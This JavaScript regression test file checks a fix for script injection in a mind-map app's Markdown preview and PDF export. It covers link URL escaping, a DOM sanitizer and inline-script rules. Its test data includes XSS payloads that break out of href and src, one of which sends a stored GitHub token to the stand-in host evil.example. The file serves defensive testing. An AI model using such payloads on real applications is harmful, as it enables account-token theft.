// A crafted map could run script in the Markdown preview and the PDF export.
// mdInlineToHtml wrote a link's URL into href="..." unescaped. A line is
// normally escaped first, but one that also holds inline HTML (<u>, <sub>) is
// run through sanitizeInlineHTML instead, and that serializer leaves " in text
// as-is - so [x](https://a/" onanimationstart='...') closed href and added a
// live handler. mdToHtml's last-pass strip only knew on*="...", not on*='...',
// and the CSP allowed inline handlers. Three layers are fixed here: the URL is
// escaped, the rendered markup is cleaned by the browser's own parser before it
// becomes DOM, and script-src no longer allows inline script at all.
import { test, describe } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync, existsSync } from 'node:fs';
import { fileURLToPath } from 'node:url';
import { dirname, join } from 'node:path';
import { loadFns, extractConst, extractFunction } from './helpers/load-app-fns.mjs';

const ROOT = join(dirname(fileURLToPath(import.meta.url)), '..');
const read = (...p) => readFileSync(join(ROOT, ...p), 'utf8');

// sanitizeInlineHTML needs a DOM. Identity is exactly what the real one returns
// for these inputs: <u> is allow-listed with no attributes, and the HTML
// serializer escapes only & < > and NBSP in text - none of which they contain.
// That is the very property that made the bug: quotes come back raw.
const { mdToHtml, mdInlineToHtml } = loadFns(
  ['mdToHtml', 'stripIndent', 'scrubRawHtmlBlock', 'mdInlineToHtmlWithMath', 'renderMdList', 'mdInlineToHtml', 'escapeHtml',
   'safeLinkHref', 'parseMapOptionsFrontmatter', 'parseFrontmatterFields', 'frontmatterFieldsToHtml'],
  { INLINE_HTML_RE: extractConst('INLINE_HTML_RE'), ENTITY_RE: extractConst('ENTITY_RE'), sanitizeInlineHTML: s => s });

const LINK = /<a href="([^"]*)" target="_blank" rel="noopener noreferrer">docs<\/a>/;
const payloads = [
  ['double-quoted handler', `<u>x</u> [docs](https://x.example/" style="animation:pulse 1s" onanimationstart="location=1")`],
  ['single-quoted handler', `<u>x</u> [docs](https://x.example/" style='animation:pulse 1s' onanimationstart='location="https://evil.example/?t="+localStorage["mindspark:gh:token"]')`],
  ['slash-separated handler', `<u>x</u> [docs](https://x.example/"/onanimationstart=location=1//)`],
];

describe('a link URL cannot break out of href', () => {
  for (const [label, line] of payloads) {
    test(label, () => {
      for (const html of [mdInlineToHtml(line, true), mdToHtml(line), mdToHtml('- ' + line)]) {
        const m = html.match(LINK);
        assert.ok(m, `the link did not come out as one intact <a> tag:\n${html}`);
        assert.ok(!m[1].includes('"'), 'a raw quote inside href ends the attribute');
        assert.match(m[1], /^https:\/\/x\.example\/&quot;/, 'the quote is kept, escaped, as part of the URL');
      }
    });
  }

  test('an ordinary link is unchanged', () => {
    assert.equal(mdInlineToHtml('<u>a</u> [docs](https://example.com/a?b=1&c=2)', true),
      '<u>a</u> <a href="https://example.com/a?b=1&c=2" target="_blank" rel="noopener noreferrer">docs</a>');
    assert.match(mdToHtml('see [docs](https://example.com/a?b=1&c=2)'),
      /<a href="https:\/\/example\.com\/a\?b=1&amp;c=2" target="_blank"/);
  });

  test('a standalone image line cannot break out of src either', () => {
    const html = mdToHtml(`![pic](https://x.example/"onerror='location=1')`);
    const m = html.match(/<img alt="([^"]*)" src="([^"]*)">/);
    assert.ok(m, `the image did not come out as one intact tag:\n${html}`);
    assert.ok(m[2].startsWith('https://x.example/&quot;'), html);
  });
});

describe('rendered Markdown reaches the DOM only through the browser-parser clean-up', () => {
  const SRC = read('public', 'app.js');

  test('both sinks use setSafePreviewHtml', () => {
    assert.doesNotMatch(SRC, /innerHTML\s*=\s*mdToHtml\(/, 'mdToHtml output must not be assigned to innerHTML directly');
    assert.match(extractFunction('mdRenderPreviewIfActive'), /setSafePreviewHtml\(prev, mdToHtml\(_mdFullText\)\)/);
    assert.match(extractFunction('mdDownloadPdf'), /setSafePreviewHtml\(root, mdToHtml\(_mdFullText\)\)/);
  });

  test('it parses inertly, drops every on* attribute and script URLs, and moves nodes in', () => {
    const fn = extractFunction('setSafePreviewHtml');
    assert.match(fn, /createElement\('template'\)/, 'parse in a <template> so nothing loads or runs');
    assert.match(fn, /name\.startsWith\('on'\)/);
    assert.match(fn, /javascript\|vbscript/);
    assert.match(fn, /replaceChildren\(tpl\.content\)/, 'move nodes, never re-serialize and re-parse');
    const drop = extractConst('PREVIEW_DROP_TAGS');
    for (const t of ['script', 'iframe', 'object', 'embed', 'style', 'base', 'form', 'set', 'animate']) assert.ok(drop.test(t), t);
  });
});

describe('no page needs inline script', () => {
  for (const page of ['index.html', 'oauth-callback.html']) {
    test(page, () => {
      const html = read('public', page);
      for (const m of html.matchAll(/<script\b([^>]*)>([\s\S]*?)<\/script>/gi)) {
        const src = m[1].match(/\ssrc="\.\/([^"]+)"/);
        assert.ok(src, `${page} has an inline <script>, which script-src 'self' blocks`);
        assert.equal(m[2].trim(), '', `${page}: a <script src> must have no inline body`);
        assert.ok(existsSync(join(ROOT, 'public', src[1])), `${page} loads ${src[1]}, which does not exist`);
      }
      // Attribute handlers on real tags (not inside comments) would be blocked too.
      const tags = html.replace(/<!--[\s\S]*?-->/g, '');
      assert.doesNotMatch(tags, /<[a-z][^>]*\son[a-z]+\s*=/i, `${page} has an inline on*= handler`);
    });
  }

  test('the offline shell caches the new script files', () => {
    const sw = read('public', 'sw.js');
    for (const f of ['boot.js', 'sw-register.js']) assert.ok(sw.includes(`'./${f}'`), f);
  });
});
